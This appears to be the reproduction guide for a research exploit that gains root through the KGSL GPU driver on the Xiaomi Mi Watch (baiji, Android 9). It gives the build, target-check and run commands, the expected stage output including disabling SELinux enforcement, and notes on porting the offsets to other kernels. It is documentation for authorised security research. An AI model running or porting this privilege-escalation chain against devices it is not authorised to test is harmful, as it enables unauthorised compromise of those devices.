# Reproduction and verification

中文版本：[`reproduction.zh-CN.md`](reproduction.zh-CN.md)

## Prerequisites

- Hardware you own or are explicitly authorised to test.
- Xiaomi Mi Watch 1st gen (`baiji`) running the tested Android 9 build.
- USB debugging enabled and the device booted normally to Android.
- Linux host with `adb`, `bash`, and either Zig or Android NDK r27.
- A clean device state is recommended; reboot before a retry if a previous run
  hangs the KGSL driver.

The exploit is tested from the `adb shell` identity (`uid 2000`). It is not a
general-purpose app-sandbox exploit.

## 1. Build

```bash
./scripts/build.sh
file bin/kgsl_baiji
```

The expected result is a statically linked 32-bit ARM executable. With Zig;
the compiler target is `arm-linux-musleabihf`, producing an ARM EABI static
binary that executes on the watch's armv7 Android userland.

Build outputs are intentionally untracked. To inspect static linkage:

```bash
file bin/kgsl_baiji
readelf -h bin/kgsl_baiji
```

## 2. Check the target

```bash
./scripts/check_target.sh
```

It must report `baiji`, Android 9, `armv7l`, a `uid=2000(shell)` identity, and
an existing `/dev/kgsl-3d0`. A different fingerprint or kernel release prints a
warning because the hardcoded physical offsets may no longer match.

For a manual read-only check:

```bash
adb shell 'getprop ro.boot.hardware; getprop ro.build.version.release'
adb shell 'uname -a; id; getenforce; ls -l /dev/kgsl-3d0'
```

## 3. Run

```bash
./scripts/run_exploit.sh
```

The script pushes `bin/kgsl_baiji` to `/data/local/tmp/kgsl_baiji`, removes stale
root-channel files, and runs it with a 180-second timeout. It then waits for
`/data/local/tmp/rootready`.

Typical stage lines include:

```text
dual map orphan=... tracked=...
data signature hits=...
stage1 candidates=...
stage2 strong=...
verified page=... e0=... owner=...
selinux_enforcing before=1 after=0
uid/caps patched uid=0 euid=0
ptes cleared uid=0 euid=0
root worker pid=...
```

Do not treat individual intermediate numbers as stable across boots; the
candidate page and owner mapping depend on allocator state.

## 4. Verify the root channel

```bash
./scripts/root_cmd.sh 'id'
./scripts/root_cmd.sh 'getenforce; cat /proc/self/attr/current'
./scripts/root_cmd.sh 'ls -l /dev/block/by-name | head'
```

`id` should contain `uid=0(root)`. `getenforce` should report `Permissive`; the
SELinux context will still be `u:r:shell:s0`, because the chain changes the
enforcing switch and credentials rather than performing a domain transition.

## 5. Confirm cleanup boundaries

A reboot clears the temporary root state:

```bash
adb reboot
```

After the device returns, `/data/local/tmp/rootready` is stale or removed and
new `adb shell` sessions are `uid=2000(shell)` again. Do not interpret a stale
file in `/data/local/tmp` as a live root process.

## Troubleshooting

- **`kgsl` open fails or driver hangs:** reboot the watch before retrying. A
  failed teardown can wedge KGSL and cause later runs to stall at the double-map
  or oracle stages.
- **`stage1 candidates=0` or no verified owner:** allocator state did not match
  this run. Reboot and retry; repeated attempts without a reboot are not
  representative.
- **`uid/caps patched` does not reach zero:** the credential layout or kernel
  build differs. Use `UIDONLY=1` for diagnostics and rederive the task/cred
  offsets against the matching kernel source.
- **Different fingerprint or kernel:** update all target constants only after
  validating them on your own device and kernel source. Do not publish a
  proprietary dump to compensate for missing offsets.

## Porting notes

The chain depends on the KGSL UAPI layout, ARMv7 PTE encoding, direct-map base,
physical task/credential layout, and SELinux enforcing address. When adapting
to another build:

1. Verify the KGSL UAPI structures and ioctl numbers from the corresponding
   public kernel source.
2. Revalidate the page-spray geometry and PTE bit masks.
3. Derive the direct-map conversion and task/credential offsets from the
   matching public kernel source.
4. Locate the SELinux enforcing symbol without hardcoding a dump from an
   unrelated build.
5. Keep device-specific raw dumps out of the repository.

## Repository hygiene

Before pushing or sharing results:

```bash
git status --short
git ls-files
```

Confirm that no `bin/`, image, dump, disassembly, proprietary library, or
vendor binary is staged. The `.gitignore` blocks common build and dump
extensions, but it is not a substitute for reviewing the file list.
